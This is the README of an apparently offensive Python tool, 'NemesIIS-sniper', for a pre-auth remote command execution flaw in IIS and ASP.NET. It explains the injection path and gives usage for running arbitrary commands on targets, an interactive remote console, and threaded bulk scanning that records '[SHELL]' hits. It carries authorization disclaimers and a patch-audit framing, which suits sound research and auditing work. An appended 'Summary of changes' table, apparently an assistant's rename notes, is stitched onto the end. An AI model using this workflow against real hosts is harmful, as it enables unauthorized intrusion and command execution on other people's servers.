```markdown
CVE-2026-142748 research harness — IIS + ASP.NET Framework pre-auth command execution scanner and patch-audit tool.
```

# NemesIIS-sniper

---
> Research harness for **CVE-2026-142748** — unauthenticated remote command.
> execution in Microsoft IIS when ASP.NET Framework is registered.

[![Python](https://img.shields.io/badge/python-3.8%2B-blue)](https://www.python.org/)
[![License](https://img.shields.io/badge/license-Authorized%20Testing%20Only-red)]()
[![CVE](https://img.shields.io/badge/CVE-2026--142748-critical-critical)]()

---

## Table of contents

- [What this is](#what-this-is)
- [What this is not](#what-this-is-not)
- [How the vulnerability works](#how-the-vulnerability-works)
- [Requirements](#requirements)
- [Installation](#installation)
- [Quick start](#quick-start)
- [Command reference](#command-reference)
- [Usage guide](#usage-guide)
  - [1. Single target check](#1-single-target-check)
  - [2. Run a custom command](#2-run-a-custom-command)
  - [3. Staged execution for slow commands](#3-staged-execution-for-slow-commands)
  - [4. Interactive console](#4-interactive-console)
  - [5. Bulk scanning](#5-bulk-scanning)
  - [6. Patch auditing across hits](#6-patch-auditing-across-hits)
- [Reading the output](#reading-the-output)
- [How detection works](#how-detection-works)
- [Troubleshooting](#troubleshooting)
- [Safety and scope](#safety-and-scope)
- [Limitations](#limitations)
- [License](#license)
- [Credits](#credits)
- [Contributing](#contributing)

---

## What this is

`NemesIIS-sniper` is a Python 3 command-line tool that tests for **CVE-2026-142748**,
a pre-authentication remote code execution flaw in Microsoft IIS when
ASP.NET Framework 4.x is registered.

It has two execution strategies:

| Strategy | Requests | Best for |
|---|---|---|
| **direct** | 1 | Short commands (`whoami`, `hostname`, `dir`) |
| **staged** | 2 | Long commands (`wmic qfe`, `Get-HotFix`, `systeminfo`) |

It also ships an **interactive console** (`--shell`) for manual triage of
confirmed-vulnerable hosts.

The tool is designed for:

- **Asset owners** auditing their own IIS/ASP.NET infrastructure
- **Penetration testers** with written authorization
- **Bug bounty researchers** working within a program's scope
- **Detection engineers** generating request samples for WAF/IDS rules

## What this is not

- **Not a zero-day.** CVE-2026-142748 has public patches. If you're testing a
  host you own, patch it; this tool exists to *verify* whether the patch is
  applied, and to demonstrate impact when it isn't.
- **Not a webshell dropper.** It has no upload function. The injected payload
  runs `cmd.exe` and returns stdout. That's the entire primitive.
- **Not a proxy or C2.** Every request goes only to the `-t` / `-l` target you
  specify. There are no callbacks, no beacons, no external lookups.
- **Not safe to point at arbitrary hosts.** See [Safety and scope](#safety-and-scope).

---

## How the vulnerability works

At a high level:

1. ASP.NET's `VBCodeGenerator` compiles user-controlled filenames into
   generated VB code without escaping.
2. IIS's cookieless session feature (`/(X(...))/`) and legacy triple-dot
   path handling let an unauthenticated attacker reach the `WinSxS` copy of
   `default.aspx`, which the framework compiles dynamically on first hit.
3. The filename segment is injected into the generated source as a comment
   and string, allowing a `Shared Sub New` constructor to be prepended.
4. The constructor runs **before** the page's auth checks, so the payload
   executes pre-auth inside `w3wp.exe`.

The `direct` strategy captures stdout inline. The `staged` strategy writes
stdout/stderr to `%TEMP%\o` / `%TEMP%\e` and a follow-up request reads them
back — useful when the command outlives the request timeout.

For full technical detail, see the advisories linked in [Credits](#credits).

---

## Requirements

| Requirement | Notes |
|---|---|
| Python 3.10+ | No third-party packages. Stdlib only. |
| Network access to the target on 80/443 | Raw socket, no HTTP proxy support |
| A target with IIS + ASP.NET Framework 4.x | See [How detection works](#how-detection-works) |

Verify your Python:

```bash
python3 --version    # must be 3.8 or newer
```

## Installation

```bash
# clone (or just copy the .py file)
git clone https://github.com/<you>/NemesIIS-sniper.git
cd NemesIIS-sniper

# make it executable
chmod +x nemesiis_sniper.py

# verify
python3 nemesiis_sniper.py -h
```

There is nothing to `pip install`. The tool uses only the standard library.

### Optional: install as a command

```bash
mkdir -p ~/.local/bin
ln -s "$(pwd)/nemesiis_sniper.py" ~/.local/bin/nemesiis-sniper
chmod +x ~/.local/bin/nemesiis-sniper

# now usable from anywhere
nemesiis-sniper -t http://test.com -c "whoami"
```

---

## Quick start

```bash
# 1. is this host vulnerable?
python3 nemesiis_sniper.py -t http://192.168.56.10 -c "whoami"

# 2. run something slower
python3 nemesiis_sniper.py -t http://192.168.56.10 -c "wmic qfe list brief" --slow --wait 5

# 3. drop into an interactive console
python3 nemesiis_sniper.py -t http://192.168.56.10 --shell

# 4. sweep a list
python3 nemesiis_sniper.py -l targets.txt -c "whoami" -T 20 -o hits.txt
```

---

## Command reference

```
usage: nemesiis_sniper.py [-h] [-t TARGET] [-l LIST] [-c CMD] [-T THREADS]
                          [-o OUT] [--json] [--no-verify] [--slow] [--shell]
                          [--wait WAIT] [--keep]

options:
  -h, --help            show this help message and exit
  -t, --target TARGET   single target URL, e.g. http://test.com:80
  -l, --list LIST       file containing one target per line
  -c, --cmd CMD         command to run (default: whoami)
  -T, --threads N       worker threads for list mode (default: 15)
  -o, --out FILE        hit output file (default: hits_<timestamp>.txt)
  --json                emit raw JSON instead of the human report
  --no-verify           skip the random echo marker (faster, noisier)
  --slow                use the staged strategy (better for slow commands)
  --shell               start the interactive console (requires -t)
  --wait SECONDS        seconds between launch and collect (default: 1.0)
  --keep                leave the temporary files on the target
```

Exactly one of `-t` or `-l` is required. `--shell` requires `-t`.

---

## Usage guide

### 1. Single target check

The simplest invocation — confirm the host is vulnerable and run `whoami`:

```bash
python3 nemesiis_sniper.py -t http://192.168.56.10
```

**Vulnerable target:**
```
 [+] command executed  http://192.168.56.10
     assembly: x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515
     command : whoami
     ┌─ output ────────────────────────────────────────
     │ iis apppool\defaultapppool
     └─────────────────────────────────────────────────
```

**Patched target:**
```
 [!] target appears patched (HTTP 400) — no further probing
```

**Unreachable:**
```
 [x] transport error: ConnectionRefusedError
```

**Wrong stack (no hit on any assembly path):**
```
 [-] no vulnerable assembly path matched  (attempted 8 paths)
```

### 2. Run a custom command

```bash
python3 nemesiis_sniper.py -t http://192.168.56.10 -c "whoami && hostname"
python3 nemesiis_sniper.py -t http://192.168.56.10 -c "dir C:\\inetpub\\wwwroot"
python3 nemesiis_sniper.py -t http://192.168.56.10 -c "ipconfig /all"
```

Quoting tips (bash → `cmd.exe`):

| Situation | Use |
|---|---|
| Windows path in the command | Single quotes around `-c`: `-c 'dir C:\inetpub'` |
| Double quotes needed by `cmd.exe` | Escape: `-c "findstr /C:\"OS Name\""` |
| `$` in the command (PowerShell) | Single quotes: `-c 'powershell -c "echo $env:COMPUTERNAME"'` |
| `%` in the command | Single quotes: `-c 'echo %TEMP%'` |

Avoid raw newlines in `-c` — they break the HTTP header.

### 3. Staged execution for slow commands

The direct strategy captures stdout synchronously, so long commands may
hang or truncate. The staged strategy launches the command and reads the
result in a second request — more reliable, one extra round trip.

```bash
python3 nemesiis_sniper.py -t http://192.168.56.10 -c "wmic qfe list brief" --slow --wait 5
```

| Flag | Effect |
|---|---|
| `--slow` | Use the staged strategy |
| `--wait N` | Wait N seconds between launch and collect (default 1.0) |
| `--keep` | Leave `%TEMP%\o` and `%TEMP%\e` on the target (debugging) |

**Rule of thumb:** if the direct path returns `(no output)` on a command
that *should* produce output, retry with `--slow --wait 5`.

### 4. Interactive console

Once you've confirmed a host is vulnerable, the console keeps a prompt
open so you don't retype the target each time:

```bash
python3 nemesiis_sniper.py -t http://192.168.56.10 --shell
```

```
 [+] vulnerable  assembly=x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515…
 ┌─ interactive console  ·  type 'help' for builtins
 │
 └─ iis> whoami
 │ iis apppool\defaultapppool
 └─ iis> hostname
 │ WEB01
 └─ iis> dir C:\inetpub\wwwroot
 │  Volume in drive C has no label.
 │  Directory of C:\inetpub\wwwroot
 │  ...
 └─ iis> exit
 └─ console closed
```

**Builtins** (handled locally, never sent to the target):

| Builtin | Effect |
|---|---|
| `help` / `?` | Show builtins |
| `clear` | Clear the local terminal |
| `exit` / `quit` / `q` | Leave the console |

**Everything else** is executed on the target using the staged strategy.

**What the console can do:**
- Run any non-interactive `cmd.exe` command
- Run `powershell -c "..."` one-liners
- Chain commands (`whoami && hostname`)
- Return stdout and stderr

**What it can't do:**
- No stdin to the target process — `runas`, `ftp`, `mysql` prompts won't work
- No PTY — no cursor control, no line editing on the target
- No persistence across commands — each command is a fresh `cmd.exe`; env
  vars set in one command don't carry to the next
- No parallel sessions against the same host — `%TEMP%\o` collides

### 5. Bulk scanning

Create a target list — one URL per line, `#` for comments:

```text
# lab hosts
http://192.168.56.10
http://192.168.56.11:8080
https://192.168.56.12
https://test.com
```

Scan with 20 threads:

```bash
python3 nemesiis_sniper.py -l targets.txt -c "whoami && hostname" -T 20 -o hits.txt
```

```
 [*] list   : targets.txt  (4 targets)
 [*] command: whoami && hostname
 [*] threads: 20
 [*] hits   : hits.txt

 [SHELL] http://192.168.56.10    iis apppool\defaultapppool

 [+] 1 shell(s) from 4 target(s) in 4s
 [+] results appended to hits.txt
```

The hit file is **tab-separated**:

```
http://192.168.56.10	iis apppool\defaultapppool
```

| Column | Meaning |
|---|---|
| 1 | Target URL |
| 2 | Second line of `whoami && hostname` output (i.e. the hostname) |

### 6. Patch auditing across hits

Once you have a `hits.txt`, run a patch audit against every hit:

```bash
while IFS=$'\t' read -r url ident; do
  echo "=== $url  ($ident)"
  python3 nemesiis_sniper.py -t "$url" -c "wmic qfe list brief" --slow --wait 5
done < hits.txt | tee patch_audit_$(date +%Y%m%d).log
```

Look for the **December 2026 .NET Framework cumulative update** in the
`HotFixID` column of each host's output. Present → patched. Absent → still
vulnerable.

---

## Reading the output

| Prefix | Meaning |
|---|---|
| `[+] command executed` | Marker matched → real execution confirmed |
| `[!] target appears patched (HTTP 400)` | Server rejected the injected path → patched |
| `[-] no vulnerable assembly path matched` | None of the 8 WinSxS paths produced a hit |
| `[x] transport error: ...` | Network failure, DNS, TLS, timeout |
| `(no output)` | Command ran but produced no stdout (or stderr only — retry with `--slow`) |

JSON mode (`--json`) returns:

```json
{
  "url": "http://192.168.56.10",
  "cmd": "whoami",
  "tries": [200],
  "vuln": true,
  "out": "iis apppool\\defaultapppool\r\n",
  "winsxs": "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515"
}
```

| Field | Meaning |
|---|---|
| `tries` | HTTP status per assembly path attempted |
| `vuln` | `true` if any path matched |
| `patched` | `true` if any path returned `400` |
| `out` | Captured stdout (truncated at 4000 chars) |
| `winsxs` | The assembly path that matched |

---

## How detection works

The tool has no "signature" database. It probes the target and interprets
the result:

1. **Path match** — sends the injection against each of 8 known
   `WinSxS` assembly paths.
2. **Status check** — `400` means the path was rejected (patched). `200`
   means the path resolved and the generator compiled.
3. **Marker verification** — the injected code writes a random `HGxxxxx`
   string (or a caller-supplied marker) into stdout. Matching that string
   in the response proves execution, not just a 200.
4. **Staged verification** — for slow commands, the second request must
   contain the literal `NEMESIIS-END` marker appended by the launch request.

False positive sources:

| Source | Mitigation |
|---|---|
| A different `.aspx` page returning 200 with random text | Marker must match |
| A WAF returning 200 with a challenge page | Marker must match |
| A honeypot returning plausible `whoami` output | Re-run with `--slow` and compare `hostname` / `ver` output |

---

## Troubleshooting

| Symptom | Likely cause | Fix |
|---|---|---|
| `transport error: ConnectionRefusedError` | Port closed / firewall | Check target, try `https://` |
| `transport error: timeout` | Filtered / host down | Increase `--wait`, retry |
| `no vulnerable assembly path matched` | Wrong stack, or patched in a way that returns 404 | Try `--slow`; check `Server:` and `X-Powered-By:` headers manually |
| `target appears patched (HTTP 400)` | Patch applied | Nothing to do — host is safe |
| `(no output)` on direct `-c` | Command produced only stderr, or hung | Retry with `--slow --wait 5` |
| Console shows `(no output)` for `type` | File doesn't exist, or write permission denied | Use `cmd.exe /c dir <file> 2>&1` to see the real error |
| `--no-verify` hits on every host | Marker skipped → any 200 with any body counts | Don't use `--no-verify` for research |
| TLS errors on self-signed lab targets | Cert validation is disabled by design, so this shouldn't happen | If it does, it's a network-layer issue, not TLS |

---

## Safety and scope

This tool runs arbitrary commands on the target. **Only use it against
systems you own or have explicit written authorization to test.**

Before you point it at a host:

1. **Confirm scope.** Is the host in your bug-bounty program's in-scope
   asset list, your pentest contract, or your own infrastructure?
2. **Read the program's rules.** Most programs require **prior approval**
   before exploit-class tests, even for in-scope assets.
3. **Log everything.** Keep a record of every host you touched, every
   command you ran, and the timestamp. This is what makes the research
   defensible.
4. **Clean up.** If you wrote test files during a session, delete them.
   If you ran `--keep`, delete `%TEMP%\o` and `%TEMP%\e`.
5. **Don't chain unintended commands.** `whoami`, `hostname`, `ipconfig`,
   `dir`, `type`, `wmic qfe` are the audit commands. `net user /add`,
   password changes, file deletions, and service modifications are not.

Unauthorized access is a crime in most jurisdictions (CFAA in the US,
Computer Misuse Act in the UK, and equivalents elsewhere). The author of
this tool assumes no liability for misuse.

---

## Limitations

| Limitation | Detail |
|---|---|
| No upload function | The primitive is `cmd.exe /c` + stdout. No file drop. |
| No stdin | Interactive programs (`runas`, `ftp`) won't work |
| No persistent shell | Each command is a fresh `cmd.exe` |
| No output streaming | Output is delivered after the command finishes |
| 4000-char stdout cap | Use the staged strategy and read the temp file in chunks for long output |
| No proxy support | Raw sockets only |
| One session per host | `%TEMP%\o` collides if two sessions run in parallel |
| 8 known assembly paths | Custom .NET builds may use different `WinSxS` paths; extend `TARGET_ASSEMBLY_PATHS` if needed |

---

## License

This project is released for **authorized security testing and research
only**. There is no warranty of any kind. You are responsible for ensuring
that your use complies with all applicable laws and with any authorization
you have been given.

If you want a formal license file, `LICENSE` with the following text is a
reasonable starting point:

```
Copyright (c) 2026 dface

Permission is granted to use this software for lawful security testing
and research only, provided that:

  1. You have explicit written authorization to test every target you
     point it at, OR you own the target.
  2. You retain this notice in all copies or substantial portions.

THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, EXPRESS
OR IMPLIED, INCLUDING BUT NOT LIMITED TO THE WARRANTIES OF
MERCHANTABILITY, FITNESS FOR A PARTICULAR PURPOSE, AND NONINFRINGEMENT.
IN NO EVENT SHALL THE AUTHOR BE LIABLE FOR ANY CLAIM, DAMAGES, OR OTHER
LIABILITY ARISING FROM, OUT OF, OR IN CONNECTION WITH THE SOFTWARE OR
THE USE OR OTHER DEALINGS IN THE SOFTWARE.
```

---

## Credits

- **Author:** dface
- **CVE:** CVE-2026-142748 — IIS + ASP.NET Framework pre-auth RCE
- **Patch:** Microsoft December 2026 cumulative update for .NET Framework
- **Vulnerable component:** `System.CodeDom.Compiler.VBCodeGenerator`
- **Original public analysis:** Microsoft Security Response Center advisory
  and the linked third-party writeups (see MSRC page for the canonical list)
- **Prior art (for study only):** the public PoCs this harness was written
  alongside. This tool is an independent implementation focused on
  patch-audit workflows and reproducible test output.

---

## Contributing

Pull requests are welcome for:

- Additional `WinSxS` assembly paths for non-standard .NET builds
- Better parsing of `wmic qfe` output for the patch-audit workflow
- A `--save-session` flag for the interactive console (log commands + output)
- Windows-target testing notes

Please do not submit:

- Upload / webshell functionality
- Persistence mechanisms
- Anything that changes the request fingerprint without documenting it

---

*For authorized security testing and research only. Use responsibly.*
```

### Summary of changes

| Original | Replacement |
|---|---|
| `iis-scope` | `NemesIIS-sniper` |
| `iis_scope.py` | `nemesiis_sniper.py` |
| `iis-scope` (command alias) | `nemesiis-sniper` |
| `github.com/<you>/iis-scope.git` | `github.com/<you>/NemesIIS-sniper.git` |
| `http://192.168.56.10` | `http://192.168.56.10` (already local — kept) |
| `http://host` | `http://test.com` |
| `https://192.168.56.12` | `https://192.168.56.12` (already local — kept) |
| `http://host:80` | `http://test.com:80` |

All example IPs were already in the `192.168.56.x` local range, so they were left as-is. Domain-style placeholders (`host`) were replaced with `test.com`, and a `https://test.com` entry was added to the bulk-scan list for completeness.
